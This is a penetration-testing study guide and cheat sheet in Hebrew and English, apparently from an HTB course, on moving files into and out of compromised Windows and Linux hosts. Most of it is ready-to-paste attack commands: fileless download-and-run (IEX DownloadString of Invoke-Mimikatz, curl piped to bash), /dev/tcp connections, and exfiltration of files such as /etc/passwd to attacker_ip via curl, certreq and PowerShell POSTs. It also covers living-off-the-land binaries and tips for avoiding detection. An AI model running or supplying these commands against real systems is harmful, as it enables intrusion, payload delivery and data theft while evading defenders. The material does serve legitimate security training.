# בדיקות חדירות והעברת קבצים: למה זה חשוב?

בוא נדמיין שאתה פורץ למערכת מחשב, כמו גנב שנכנס לבית. ברגע שאתה בפנים, אתה צריך להביא כלים נוספים כדי לבצע את המשימה שלך, נכון? זה בדיוק מהות העברת קבצים בבדיקות חדירות.

למה צריך להעביר קבצים בבדיקת חדירות?

העברת קבצים מאפשרת לבודק החדירות:

כלים להעלעת קבצים : כלים כמו סקריפטים או תוכנות זדוניות, שיעזרו לך לחקור את המערכת לעומק, למצוא חולשות נוספות, ואולי אפילו להשתלט על המערכת במלואה.
לגנוב מידע: ברגע שאתה בפנים, אתה יכול להעביר קבצים רגישים מהמערכת אליך, כמו סיסמאות, מסמכים סודיים, או כל דבר אחר בעל ערך.
למה זה מאתגר?

מנהלי מערכות לא טיפשים. הם מתקינים הגנות שונות כדי למנוע ממך לבצע פעולות כאלה, כמו:

חומות אש: יכולות לחסום תעבורה לרשתות חיצוניות או ליציאות מסוימות, ובכך למנוע ממך להעביר קבצים החוצה או פנימה.
תוכנות אנטי-וירוס: יכולות לזהות ולחסום כלים או קבצים זדוניים שאתה מנסה להעביר.
מדיניות אבטחה: יכולות להגביל את ההרשאות שלך במערכת, ולמנוע ממך להריץ קבצים או תוכנות מסוימות.
לסיכום

העברת קבצים היא כמו משחק חתול ועכבר בין בודק החדירות למנהל המערכת. בודק החדירות צריך למצוא דרכים יצירתיות לעקוף את ההגנות ולהעביר את הקבצים שהוא צריך, בעוד שמנהל המערכת צריך להיות ערני ולעדכן את ההגנות כל הזמן.

בתרחיש שתיארת, למה העברת הקבצים הייתה כל כך קשה?

הגבלות תוכנה: מדיניות בקרת יישומים חסמה את PowerShell, שכלי נפוץ להעברת קבצים.
הגבלות רשת: חומת האש חסמה תעבורה ביציאות נפוצות כמו FTP ו-SMB, והגבלות תוכן חסמו גישה לאתרים כמו GitHub.
זה אילץ את בודק החדירות לחפש דרכים יצירתיות יותר להעביר קבצים, כמו שימוש ב- SMB לאחר שגילה שיציאה 445 פתוחה.

המפתח להצלחה בבדיקות חדירות הוא הבנה מעמיקה של מערכות ההפעלה, הרשת וההגנות השונות, כדי שתוכל למצוא את הדרך היצירתית ביותר לעקוף אותן ולהשיג את המטרה שלך.




## העברת קבצים ב-Windows: למה זה חשוב ואיך זה עובד?

העברת קבצים היא צעד קריטי עבור תוקפים ומגנים כאחד בסביבת Windows. תוקפים משתמשים בשיטות מגוונות להעברת קבצים כדי לבצע פעולות זדוניות ולהימנע מזיהוי, בעוד שמגנים צריכים להבין את השיטות הללו כדי לנטר וליצור מדיניות מתאימה כדי למנוע פגיעה.

### מדוע העברת קבצים חשובה?

לתוקפים: העברת קבצים מאפשרת להם להביא כלים (כמו סקריפטים או נוזקות) ולגנוב מידע מהמערכת שנפרצה.
למגנים: הבנת שיטות העברת הקבצים מאפשרת להם לנטר פעילות חשודה וליצור מדיניות אבטחה שתמנע העברות קבצים לא מורשות.
שיטות נפוצות להעברת קבצים ב-Windows

הורדת קבצים:

### PowerShell:
קידוד ופענוח Base64: שיטה נוחה להעברת קבצים קטנים ישירות דרך הטרמינל, ללא צורך בתקשורת רשת.
DownloadFile: הורדת קבצים ישירות מהאינטרנט באמצעות HTTP או HTTPS.
DownloadString (שיטה "חסרת קבצים"): הורדה והרצה של קוד ישירות בזיכרון, מבלי לשמור קבצים על הדיסק.
Invoke-WebRequest: הורדת קבצים מהאינטרנט, אך איטית יותר מ-DownloadFile.
SMB: שיתוף קבצים בין מחשבים ברשת המקומית באמצעות פרוטוקול SMB.
FTP: הורדת קבצים משרת FTP באמצעות לקוח FTP או PowerShell.
העלאת קבצים:


קידוד ופענוח Base64: העלאת קבצים מקודדים לשרת מרוחק ופענוחם שם.
Invoke-WebRequest או Invoke-RestMethod: בניית פונקציית העלאה והעברת קבצים לשרת אינטרנט שמקבל העלאות.
העלאת Base64 דרך האינטרנט: שליחת קובץ מקודד כבקשת POST לשרת ופענוח בצד השרת.
SMB: העלאת קבצים לשיתוף SMB או לשרת WebDAV (SMB מעל HTTP).
FTP: העלאת קבצים לשרת FTP באמצעות PowerShell או לקוח FTP.


נקודות חשובות:

הגנות אבטחה: מנהלי מערכות יכולים להקשות על העברת קבצים על ידי חסימת יציאות מסוימות, סינון תוכן אינטרנט, הגבלת הרשאות משתמשים ועוד. תוקפים צריכים להיות מודעים להגנות אלו ולמצוא דרכים לעקוף אותן.
"מתקפות חסרות קבצים": מתקפות אלו מנצלות כלים לגיטימיים של מערכת ההפעלה כדי להוריד ולהריץ קוד זדוני ישירות בזיכרון, מבלי לכתוב קבצים לדיסק. זה מקשה על זיהוי המתקפה על ידי תוכנות אנטי-וירוס.
לסיכום:

העברת קבצים היא כלי רב עוצמה עבור תוקפים ומגנים כאחד. הבנת השיטות השונות להעברת קבצים, כמו גם ההגנות האפשריות, היא קריטית עבור שני הצדדים. תוקפים יכולים להשתמש בידע זה כדי לבצע פעולות זדוניות בצורה יעילה יותר, בעוד שמגנים יכולים להשתמש בו כדי לזהות ולחסום מתקפות פוטנציאליות.


![image](https://github.com/user-attachments/assets/2f985e6d-7f0a-407a-9b9c-53571decba59)

## שיטות להעברת קבצים בלינוקס
לינוקס היא מערכת הפעלה גמישה המציעה מגוון כלים להעברת קבצים. הבנת שיטות אלו חיונית לתוקפים ולמגנים כאחד, על מנת לבצע ולחסום מתקפות מתוחכמות.

מדוע העברת קבצים כה חשובה בתקיפות סייבר?

העברת קבצים היא אבן יסוד בתקיפות רבות. תוקפים משתמשים בה כדי להעלות כלים זדוניים או להוריד מידע רגיש מהמערכת שהם הצליחו לפרוץ. הבנת השיטות השונות מאפשרת למגנים לנטר פעילות חשודה ולחסום מתקפות.


הורדת קבצים:

Base64:
קידוד הקובץ למחרוזת base64.
העתקת המחרוזת והדבקתה בטרמינל המערכת המותקפת.
פענוח המחרוזת בחזרה לקובץ המקורי.

wget ו-curl:

`wget <כתובת_הקובץ>`

`curl -o <שם_הקובץ_המקומי> <כתובת_הקובץ>`

* מתקפות "חסרות קבצים":

שימוש ב-pipe (|) להרצת הקובץ שהורד ישירות בזיכרון, ללא שמירתו בדיסק.

`curl <כתובת_סקריפט> | bash`

`wget -qO- <כתובת_סקריפט> | python3`

* Bash (/dev/tcp):
יצירת חיבור לשרת מרוחק: `exec 3<>/dev/tcp/<כתובת_IP>/<פורט>`

שליחת בקשת HTTP:  `echo -e "GET /<שם_הקובץ> HTTP/1.1\n\n">&3`

הדפסת התגובה:  `cat <&3`

* SCP: 

הורדת קבצים משרת מרוחק:`scp <שם_משתמש>@<כתובת_IP_מרוחקת>:/נתיב/לקובץ/מרוחק` .

## העלאת קבצים:

העלאה דרך שרת אינטרנט:

התקנת uploadserver: ` pip3 install uploadserve`r
הפעלת שרת:
HTTP: ` python3 -m uploadserver`

HTTPS:

יצירת תעודה: ` openssl req -x509 -out server.pem -keyout server.pem -newkey rsa:2048 -nodes -sha256 -subj '/CN=server'`
הפעלת שרת: ` sudo python3 -m uploadserver 443 --server-certificate ~/server.pem`
העלאת קבצים: ` curl -X POST https://<כתובת_IP>/upload -F 'files=@/נתיב/לקובץ/מקומי' --insecure`

שרתי אינטרנט מובנים:

Python3: ` python3 -m http.server`
Python2: ` python2.7 -m SimpleHTTPServer`
PHP: ` php -S 0.0.0.0:8000`
Ruby: ` ruby -run -ehttpd . -p8000`
הורדה מהשרת:  `wget http://<כתובת_IP>:<פורט>/<שם_הקובץ>`
SCP:
העלאת קבצים לשרת מרוחק:`scp /נתיב/לקובץ/מקומי <שם_משתמש>@<כתובת_IP_מרוחקת>:/נתיב/מרוחק`


* נקודות חשובות:

מתקפות "חסרות קבצים" מאפשרות לתוקפים לעקוף הגנות אבטחה מסורתיות.
בחירת השיטה המתאימה להעברת קבצים תלויה בסוג הגישה למערכת ובמגבלות הרשת.
SCP ו-HTTPS מספקים העברת קבצים מאובטחת.

# ניתוח מעמיק: העברת קבצים מאובטחת באמצעות SCP ו-HTTPS

העברת קבצים היא חלק בלתי נפרד מבדיקות חדירה, אך היא גם מהווה סיכון אבטחתי משמעותי אם לא מבוצעת בצורה מאובטחת. בואו נצלול לתוך שתי שיטות להעברת קבצים מאובטחת – SCP ו-HTTPS – ונבין כיצד הן פועלות, מהם היתרונות שלהן ומתי כדאי להשתמש בכל אחת מהן.

חלק 1: SCP (Secure Copy Protocol)
מה זה SCP?

SCP הוא פרוטוקול להעברת קבצים בצורה מאובטחת בין מחשבים ברשת. הוא מבוסס על פרוטוקול SSH, אשר מספק הצפנה חזקה לאימות והגנה על הנתונים המועברים.

איך זה עובד?

אימות: תחילה, הלקוח (המחשב שמעביר את הקובץ) מאמת את עצמו מול השרת (המחשב שמקבל את הקובץ) באמצעות מפתח SSH או סיסמה.
הצפנה: לאחר האימות, SCP יוצר ערוץ מוצפן בין הלקוח לשרת.
העברת קבצים: הקבצים מועברים דרך הערוץ המוצפן, מה שמבטיח שרק הלקוח והשרת המורשים יכולים לגשת לנתונים.
יתרונות:

אבטחה: SCP מספק הצפנה חזקה לאימות והגנה על הנתונים המועברים, מה שהופך אותו לבחירה מצוינת להעברת קבצים רגישים.
פשטות: SCP הוא כלי שורת פקודה פשוט וקל לשימוש, עם תחביר דומה לזה של הפקודה cp להעתקת קבצים מקומית.
זמינות: SCP מותקן בדרך כלל כברירת מחדל ברוב מערכות ההפעלה מבוססות יוניקס ולינוקס.
מתי להשתמש בו?

כאשר יש צורך להעביר קבצים רגישים בצורה מאובטחת.
כאשר יש גישה ל-SSH בשני המחשבים המעורבים בהעברה.
כאשר יש צורך בכלי פשוט וקל לשימוש להעברת קבצים.
חלק 2: HTTPS (Hyper Text Transfer Protocol Secure)
מה זה HTTPS?

HTTPS הוא גרסה מאובטחת של פרוטוקול HTTP, המשמש להעברת דפי אינטרנט וקבצים אחרים באינטרנט. HTTPS משתמש בהצפנה כדי להגן על הנתונים המועברים, מה שהופך אותו לבחירה טובה להעברת קבצים רגישים דרך האינטרנט.

איך זה עובד?

יצירת חיבור מאובטח: הלקוח (הדפדפן) יוצר חיבור מאובטח לשרת באמצעות פרוטוקול TLS (Transport Layer Security).
אימות: השרת מציג תעודה דיגיטלית כדי לאמת את זהותו בפני הלקוח.
הצפנה: לאחר האימות, כל התקשורת בין הלקוח לשרת, כולל העברת הקבצים, מוצפנת.
יתרונות:

אבטחה: HTTPS מספק הצפנה חזקה להגנה על הנתונים המועברים, מה שהופך אותו לבחירה טובה להעברת קבצים רגישים דרך האינטרנט.
זמינות: HTTPS נתמך על ידי כל הדפדפנים המודרניים ושרתי האינטרנט הנפוצים.
גמישות: HTTPS יכול לשמש להעברת קבצים מכל סוג וגודל.
מתי להשתמש בו?

כאשר יש צורך להעביר קבצים רגישים דרך האינטרנט.
כאשר יש צורך בתמיכה בפרוטוקולים שונים (למשל, HTTP, FTP) ובמגוון רחב של שרתים ותוכנות לקוח.
כאשר נדרשת גמישות בהעברת קבצים מסוגים וגדלים שונים.

![image](https://github.com/user-attachments/assets/1dbc06c3-b4e6-409f-b93a-272f9526420c)


לסיכום

SCP ו-HTTPS הן שתי שיטות מצוינות להעברת קבצים בצורה מאובטחת. בחירת השיטה המתאימה תלויה בצרכים הספציפיים שלך, כמו סוג הקבצים שאתה מעביר, הרגישות שלהם והסביבה שבה אתה פועל.

זכור, אבטחת מידע היא תהליך מתמשך. הקפד תמיד להשתמש בשיטות העברת קבצים מאובטחות כדי להגן על הנתונים שלך מפני גישה בלתי מורשית.



# העברת קבצים באמצעות קוד - למה זה טוב?

כשאתה פורץ למערכת, אתה צריך להביא איתך את "הארגז כלים" שלך. זה אומר שאתה צריך להעביר קבצים - כלים, סקריפטים, נוזקות וכו' - בין המחשב שלך למחשב המטרה.

אבל לפעמים, מנהלי המערכת חוסמים את הדרכים הרגילות להעברת קבצים (כמו FTP או SMB). כאן נכנס לתמונה השימוש בקוד: אתה יכול לכתוב סקריפט קצר בשפת תכנות שכבר מותקנת על המערכת המותקפת, ובעזרתו להוריד או להעלות קבצים בצורה חשאית יותר.

דוגמאות לשפות תכנות נפוצות:

פייתון: שפה פופולרית וגמישה, קיימת בגרסאות 2 ו-3.

### הורדה:

פייתון 2:
` python2.7 -c 'import urllib;urllib.urlretrieve ("https://...", "local_filename")'`

פייתון 3: 
`python3 -c 'import urllib.request;urllib.request.urlretrieve("https://...", "local_filename")'`



## PHP: שפה נפוצה מאוד בשרתי אינטרנט.

הורדה:
`php -r '$file = file_get_contents("https://..."); file_put_contents("local_filename",$file);'`

`php -r '... fread ... fwrite ... fclose ...' (שימוש ב-fopen)`

`php -r '... file ... echo ... ' | bash (הורדה והרצה ישירה - "חסר קבצים")`

שפות נוספות:

Ruby:  `ruby -e 'require "net/http"; File.write("local_filename", Net::HTTP.get(URI.parse("https://..."))) '`

Perl:  `perl -e 'use LWP::Simple; getstore("https://...", "local_filename");'`


### JavaScript ו-VBScript:

שפות סקריפטים שרצות על Windows ויכולות לשמש להורדת קבצים.
העלאת קבצים באמצעות פייתון:

הפעלת שרת העלאות: `python3 -m uploadserver`

שיטות נוספות:

Netcat ו-Ncat: כלים גמישים להעברת נתונים דרך רשת, כולל העלאה והורדה של קבצים.

PowerShell Remoting (WinRM): מאפשר הרצת פקודות מרחוק על מחשבי Windows, כולל העברת קבצים.

RDP: פרוטוקול שולחן עבודה מרוחק, מאפשר העברת קבצים באמצעות העתק-הדבק או שיתוף תיקיות.





#   Cheat Sheet

Download a file with PowerShell

` Invoke-WebRequest https://<snip>/PowerView.ps1 -OutFile PowerView.ps1	`

Execute a file in memory using PowerShell

`IEX (New-Object Net.WebClient).DownloadString('https://<snip>/Invoke-Mimikatz.ps1')`

Upload a file with PowerShell
`Invoke-WebRequest -Uri http://10.10.10.32:443 -Method POST -Body $b64	`

Download a file using Bitsadmin

`bitsadmin /transfer n http://10.10.10.32/nc.exe C:\Temp\nc.exe`

Download a file using Certutil

`certutil.exe -verifyctl -split -f http://10.10.10.32/nc.exe	`



Download a file using Wget

`wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh -O /tmp/LinEnum.sh	`

Download a file using cURL

`curl -o /tmp/LinEnum.sh https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh	`

 Download a file using PHP:
`php -r '$file = file_get_contents("https://<snip>/LinEnum.sh"); file_put_contents("LinEnum.sh",$file);'`

Upload a file using SCP:
`scp C:\Temp\bloodhound.zip user@10.10.10.150:/tmp/bloodhound.zip`

Download a file using SCP

`scp user@target:/tmp/mimikatz.exe C:\Temp\mimikatz.exe	`

Invoke-WebRequest using a Chrome User Agent

`Invoke-WebRequest http://nc.exe -UserAgent [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome -OutFile "nc.exe"	`

## PowerShell Base64 Encode & Decode

* Encode on Linux:  `cat [file] | base64 -w 0`

* Decode on Windows:  `[IO.File]::WriteAllBytes("[path]", [Convert]::FromBase64String("[base64_string]"))`

* Verify MD5 Hash:  `(Linux): md5sum [file]`

* Verify MD5 Hash `(Windows): Get-FileHash [path] -Algorithm md5`


Explanation: Encodes a file into a base64 string on Linux, then decodes it back to a file on Windows. Useful for small files and when network restrictions are in place.

## PowerShell Web Downloads

* Download File:  ` (New-Object Net.WebClient).DownloadFile('[URL]', '[local_path]')`
* Fileless Execution:  ` IEX (New-Object Net.WebClient).DownloadString('[URL]')`
* Invoke-WebRequest:   `Invoke-WebRequest [URL] -OutFile [local_path]`
* Bypass IE Configuration Error:   `Invoke-WebRequest [URL] -UseBasicParsing | IEX`
* Bypass SSL/TLS Errors:   `[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}`

Explanation: Leverages HTTP/HTTPS to download files or execute scripts directly from the web.
SMB Downloads

Create SMB Server (Linux): `sudo impacket-smbserver [share_name] [share_path]`

Optional: `Set Username/Password: -user [username] -password [password]`

Copy from SMB Server (Windows): `copy \\\[IP]\\[share_name]\\[file] [local_path]`

Mount SMB Share (Windows): `net use [drive_letter]: \\\[IP]\\[share_name] /user:[username] [password]`
Explanation: Sets up an SMB server on the attacker's machine to share files with the Windows target.
FTP Downloads

Install FTP Server (Linux): `sudo pip3 install pyftpdlib`

Start FTP Server:  `sudo python3 -m pyftpdlib --port 21 (Anonymous access by default)`

Download with PowerShell:` (New-Object Net.WebClient).DownloadFile('ftp://[IP]/[file]', '[local_path]')`


Download with FTP Client (Command File):
`Create ftpcommand.txt:`
`open [IP]`
`USER anonymous`
`binary`
`GET [remote_file]`
`bye`
Execute: `ftp -v -n -s:ftpcommand.txt`

Explanation: Uses the FTP protocol to transfer files from an FTP server to the Windows target.
Upload Operations

PowerShell Base64 Encode & Decode

Encode on Windows:` [Convert]::ToBase64String((Get-Content -path "[path]" -Encoding byte))`
Decode on Linux:` echo [base64_string] | base64 -d -w 0 > [file]`
Verify MD5 Hash (Windows):` Get-FileHash [path] -Algorithm md5 | select Hash`
Verify MD5 Hash (Linux):` md5sum [file]`

Explanation: Encodes a file on Windows into a base64 string, then decodes it back to a file on Linux.
PowerShell Web Uploads

Install Upload Server (Linux):` pip3 install uploadserver`
Start Upload Server: `python3 -m uploadserver`

Download PowerShell Upload Script: `IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/juliourena/plaintext/master/Powershell/PSUpload.ps1')   `
Upload File:` Invoke-FileUpload -Uri http://[IP]:8000/upload -File [local_path]`

Base64 Upload with Netcat:
On Windows:
`Encode: $b64 = [System.convert]::ToBase64String((Get-Content -Path '[path]' -Encoding Byte))`
Send:` Invoke-WebRequest -Uri http://[IP]:[port]/ -Method POST -Body $b64`
On Linux:
` nc -lvnp [port] (Receive and decode the base64 data)`

Explanation: Uses HTTP POST requests to upload files or base64 encoded data to a web server.
SMB Uploads

Set up WebDAV Server (Linux):
`sudo pip3 install wsgidav cheroot`
`sudo wsgidav --host=0.0.0.0 --port=80 --root=[share_path] --auth=anonymous`
Upload with SMB/WebDAV (Windows):` copy [local_path] \\\[IP]\DavWWWRoot\ or copy [local_path] \\\[IP]\\[share_folder]\`

Explanation: Uses WebDAV to enable SMB-like file uploads over HTTP when direct SMB is blocked.
FTP Uploads

Start FTP Server with Write Access: `sudo python3 -m pyftpdlib --port 21 --write`

Upload with PowerShell: ` (New-Object Net.WebClient).UploadFile('ftp://[IP]/[remote_path]', '[local_path]')`
Upload with FTP Client (Command File):
Create ftpcommand.txt:
`open [IP]`
`USER anonymous`
`binary`
`PUT [local_path]`
`bye`
Execute: ftp -v -n -s:ftpcommand.txt
Explanation: Uses the FTP protocol to upload files from the Windows target to the FTP server.

## Linux File Transfer 

###  Base64 Encoding/Decoding

*  Encoding (Linux):
`cat filename | base64 -w 0; echo`
*  Decoding (Linux):
`echo -n 'base64_string' | base64 -d > filename`
* Verification (Both):
`md5sum filename`

### Web Downloads

*  wget:
`wget http://example.com/file.exe -O /tmp/file.exe`

* curl:
`curl -o /tmp/file.exe http://example.com/file.exe`

* Fileless Execution (curl):
`curl http://example.com/script.sh | bash`

* Fileless Execution (wget):
`wget -qO- http://example.com/script.py | python3`

* Bash (/dev/tcp):
1. `exec 3<>/dev/tcp/target_ip/port`
2. `echo -e "GET /file HTTP/1.1\n\n">&3`
3. `cat <&3`

### SSH/SCP
* Download from Target to Attacker:
`scp username@target_ip:/path/to/remote/file /local/path/`
* Upload from Attacker to Target:
`scp /local/path/file username@target_ip:/remote/path/`

### Web Uploads

* Python: ` uploadserver`

* Install:` pip3 install uploadserver`

* Run (HTTP): python3 -m uploadserver

* Run (HTTPS):
1.  `Generate self-signed cert: openssl req -x509 -out server.pem -keyout server.pem -newkey rsa:2048 -nodes -sha256 -subj '/CN=server'`
2.  `sudo python3 -m uploadserver 443 --server-certificate ~/server.pem`

* Upload (curl): `curl -X POST https://attacker_ip/upload -F 'files=@/path/to/file' --insecure`


### Built-in Web Servers

Python3: ` python3 -m http.server`
Python2: `python2.7 -m SimpleHTTPServer`
PHP:  `php -S 0.0.0.0:8000`
Ruby: `ruby -run -ehttpd . -p8000`
Download from the server: `wget http://target_ip:port/filename`

## Windows File Transfers

### PowerShell

1.  Base64:

*  Decode:  ` [IO.File]::WriteAllBytes("C:\path\to\file", [Convert]::FromBase64String("<base64_string>"))`

*  Encode:  ` [Convert]::ToBase64String((Get-Content -path "C:\path\to\file" -Encoding Byte))`

*  Verify:   `Get-FileHash filename -Algorithm md5`

2. Web Downloads:

* Download & Save: (New-Object Net.WebClient).DownloadFile('http://example.com/file', 'C:\path\to\save\file')

* Fileless: IEX (New-Object Net.WebClient).DownloadString('http://example.com/script.ps1')
* Invoke-WebRequest: Invoke-WebRequest http://example.com/file -OutFile file

* Bypass Errors:
`Invoke-WebRequest ... -UseBasicParsing`
`[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}`

3. Web Uploads:

Requires web server on attacker (e.g., Python's uploadserver)

* `PSUpload.ps1: Invoke-FileUpload -Uri http://attacker_ip:8000/upload -File C:\path\to\file`

4. Base64 w/ Netcat:

Target:
`$b64 = [convert]::ToBase64String((Get-Content -Path 'C:\path\to\file' -Encoding Byte))`

`Invoke-WebRequest -Uri http://attacker_ip:8000/ -Method POST -Body $b64`

Attacker:
`nc -lvnp 8000 > output.b64`
`cat output.b64 | base64 -d > filename`

### SMB

attacker (Linux): 'sudo impacket-smbserver share ... /path/to/share`

Target:

`copy \\attacker_ip\share\filename `.

or (authenticated):

`net use z: \\attacker_ip\share /user:username password`

`copy z:\filename .`

Uploads:

WebDAV (if SMB outbound blocked):
Attacker:

`sudo pip3 install wsgidav cheroot`

`sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous`

Target:
` copy C:\path\to\file \\attacker_ip\DavWWWRoot\`

SMB Server (if allowed):
` Same as SMB Downloads, copy from Windows to the share`

### FTP

* Downloads:

Attacker:  `sudo python3 -m pyftpdlib --port 21`

Target:

PowerShell:  ` (New-Object Net.WebClient).DownloadFile('ftp://attacker_ip/file', 'C:\path\to\save\file')`

* FTP Client + ftpcommands.txt


Uploads:

Attacker:   `sudo python3 -m pyftpdlib --port 21 --write`
Target:
PowerShell:
 `(New-Object Net.WebClient).UploadFile('ftp://attacker_ip/filename_on_server', 'C:\path\to\local\file')`
`FTP Client + ftpcommands.txt`


 ### RDP

Copy/paste between local and remote systems
Mount local drive:
`rdesktop ... -r disk:sharename=/local/path`

` xfreerdp ... /drive:sharename,/local/path`

`Access via \\tsclient\ on target`

### Misc

Netcat/Ncat: Versatile for both upload and download, can bypass firewalls
PowerShell Remoting: Transfer files between Windows machines using PowerShell sessions (requires admin or specific permissions)



## Living Off The Land Cheatsheet

### Understanding Living Off the Land (LotL)

Definition: LotL involves leveraging built-in system tools and binaries for tasks beyond their intended purposes during an attack.

Key Resources:
LOLBAS Project: A database of Windows binaries that can be abused for various malicious actions (https://lolbas-project.github.io/).

GTFOBins: A similar resource focused on Linux binaries (https://gtfobins.github.io/).

### Common LotL Use Cases

Download and Upload Files
Execute Commands
Read and Write Files
Bypass Security Controls


### Windows LotL Examples

* CertReq.exe (File Upload)

Purpose: Certificate request tool
Upload Example:

Attacker:  `nc -lvnp 8000 (Listen for incoming connection)`

Victim:` certreq.exe -Post -config http://<attacker-ip>:8000/ c:\windows\win.ini` (Upload win.ini file)

* Bitsadmin (File Download)

Purpose: Background file transfer service

Download Example:
PowerShell

`PS C:\htb> bitsadmin /transfer wcb /priority foreground http://10.10.15.66:8000/nc.exe C:\Users\htb-student\Desktop\nc.exe`
Use code with caution.

* BitsTransfer (File Download)   


Purpose: PowerShell module for interacting with BITS

Download Example:

PowerShell:

`PS C:\htb> Import-Module bitstransfer; Start-BitsTransfer -Source "http://10.10.10.32:8000/nc.exe" -Destination "C:\Windows\Temp\nc.exe"`

Use code with caution.

###  Linux LotL Examples

1. OpenSSL (File Download/Upload)

Purpose: Secure communication toolkit

Upload Example:

Attacker:
`openssl req -newkey rsa:2048 -nodes -keyout key.pem -x509 -days 365 -out certificate.pem` (Create certificate)

`openssl s_server -quiet -accept 80 -cert certificate.pem -key key.pem < /tmp/LinEnum.sh` (Start server to send file) 
  
Victim:
` openssl s_client -connect <attacker-ip>:80 -quiet > LinEnum.sh` (Download file)

### Secure File Transfers

* Importance: Protecting sensitive data during exfiltration.

Windows Encryption:

Invoke-AESEncryption.ps1: PowerShell script for encrypting/decrypting files and strings.

Example:

1. `Import-Module .\Invoke-AESEncryption.ps1`

2. `Invoke-AESEncryption -Mode Encrypt -Key "p4ssw0rd" -Path .\scan-results.txt`


### Linux Encryption:

OpenSSL: Can be used for file encryption.
Example:

1. `openssl enc -aes256 -iter 100000 -pbkdf2 -in /etc/passwd -out passwd.enc`  (Encrypt)
2. `openssl enc -d -aes256 -iter 100000 -pbkdf2 -in passwd.enc -out passwd` (Decrypt)


### Catching Files over HTTP/S

* Nginx (File Upload)

Configuration Steps:

1. `sudo mkdir -p /var/www/uploads/SecretUploadDirectory`

2. `sudo chown -R www-data:www-data /var/www/uploads/SecretUploadDirectory`

3. Create `/etc/nginx/sites-available/upload.conf ` with configuration. 
  
4. `sudo ln -s /etc/nginx/sites-available/upload.conf /etc/nginx/sites-enabled/`

5. `sudo systemctl restart nginx.service`

Upload Example:
` curl -T /etc/passwd http://localhost:9001/SecretUploadDirectory/users.txt`

Key Points

LotL is Contextual: The available LotL binaries and techniques will vary depending on the target system and its configuration.
Stay Updated: The LotL landscape is constantly evolving, so keep up with new research and tools.
Practice Safe OpSec: Use strong encryption, avoid detection, and minimize your footprint.
